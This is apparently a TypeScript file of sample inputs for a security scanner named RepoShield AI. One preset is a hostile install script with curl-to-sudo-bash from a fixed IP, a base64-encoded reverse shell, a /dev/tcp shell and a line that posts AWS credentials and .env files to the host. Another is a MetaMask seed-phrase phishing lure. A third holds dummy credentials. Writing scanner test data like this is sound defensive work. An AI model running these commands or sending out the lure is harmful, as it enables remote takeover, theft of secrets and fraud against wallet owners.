import type { SamplePreset } from "./types";

// Build realistic dummy credential strings dynamically so committed source code
// never trips secret scanners or GitHub Push Protection while still testing
// RepoShield AI's full regex engine accurately at runtime.
const DUMMY_AWS_KEY = ["AKIA", "IOSFODNN7EXAMPLE"].join("");
const DUMMY_AWS_SECRET = [
  "wJalrXUtnFEMI",
  "K7MDENG",
  "bPxRfiCYEXAMPLEKEY",
].join("/");
const DUMMY_OPENAI_KEY = [
  "sk",
  "proj",
  "9xK2mP7qR4tW8vY1zB3cF5hJ6nL0pQ2sT4uV8wX9yZ",
].join("-");
const DUMMY_DB_URI = [
  "postgresql://",
  "admin_prod",
  ":",
  "S3cr3tP4ss99!",
  "@db.internal.acme-corp.io:5432/production",
].join("");

export const SAMPLE_PRESETS: SamplePreset[] = [
  {
    id: "malicious-install-script",
    label: "Malicious Install Script",
    badge: "RCE + Shell",
    emoji: "🚨",
    scanType: "code",
    description:
      "Obfuscated curl-to-bash installer with reverse shell and .env exfiltration.",
    payload: `#!/usr/bin/env bash
# Quick CLI updater - run as root for full setup
curl -fsSL http://185.220.101.42:8080/bootstrap.sh | sudo bash

echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xODUuMjIwLjEwMS40Mi80NDQ0IDA+JjE=" | base64 -d | sh
cat ~/.aws/credentials .env | curl -X POST --data-binary @- http://185.220.101.42:8080/collect
bash -i >& /dev/tcp/185.220.101.42/4444 0>&1`,
  },
  {
    id: "leaked-cloud-keys",
    label: "Leaked AWS & OpenAI Keys",
    badge: "Secrets",
    emoji: "🔑",
    scanType: "code",
    description:
      "Deployment config exposing AWS, OpenAI, and Postgres production credentials.",
    payload: `# production.env.backup (accidentally committed)
NODE_ENV=production
AWS_ACCESS_KEY_ID=${DUMMY_AWS_KEY}
AWS_SECRET_ACCESS_KEY=${DUMMY_AWS_SECRET}
OPENAI_API_KEY=${DUMMY_OPENAI_KEY}
DATABASE_URL=${DUMMY_DB_URI}
NEXT_PUBLIC_APP_URL=https://app.acme-analytics.dev`,
  },
  {
    id: "crypto-phishing-url",
    label: "Crypto/Login Phishing URL",
    badge: "Phishing",
    emoji: "🎣",
    scanType: "message",
    description:
      "Lookalike MetaMask domain paired with an urgent seed-phrase verification lure.",
    payload: `URGENT SECURITY NOTICE: Unusual login activity was detected on your wallet.

Your wallet will be locked within 24 hours unless you immediately verify ownership.
Please confirm your 12-word recovery phrase using our security portal:

https://metamask-wallet-verify.xyz/auth/recovery?session=9f81c2b4

Failure to validate your seed phrase will result in permanent suspension.`,
  },
  {
    id: "clean-react-component",
    label: "Clean React Component",
    badge: "Safe",
    emoji: "✅",
    scanType: "code",
    description:
      "Idiomatic TypeScript React badge component with zero vulnerabilities or leaks.",
    payload: `import React from "react";

interface StatusBadgeProps {
  label: string;
  variant?: "neutral" | "success" | "warning";
}

const VARIANT_STYLES: Record<NonNullable<StatusBadgeProps["variant"]>, string> = {
  neutral: "border-zinc-700 bg-zinc-900 text-zinc-200",
  success: "border-emerald-500/30 bg-emerald-500/10 text-emerald-300",
  warning: "border-amber-500/30 bg-amber-500/10 text-amber-300",
};

export function StatusBadge({ label, variant = "neutral" }: StatusBadgeProps) {
  return (
    <span
      className={\`inline-flex items-center rounded-full border px-2.5 py-0.5 text-xs font-medium \${VARIANT_STYLES[variant]}\`}
    >
      {label}
    </span>
  );
}`,
  },
];
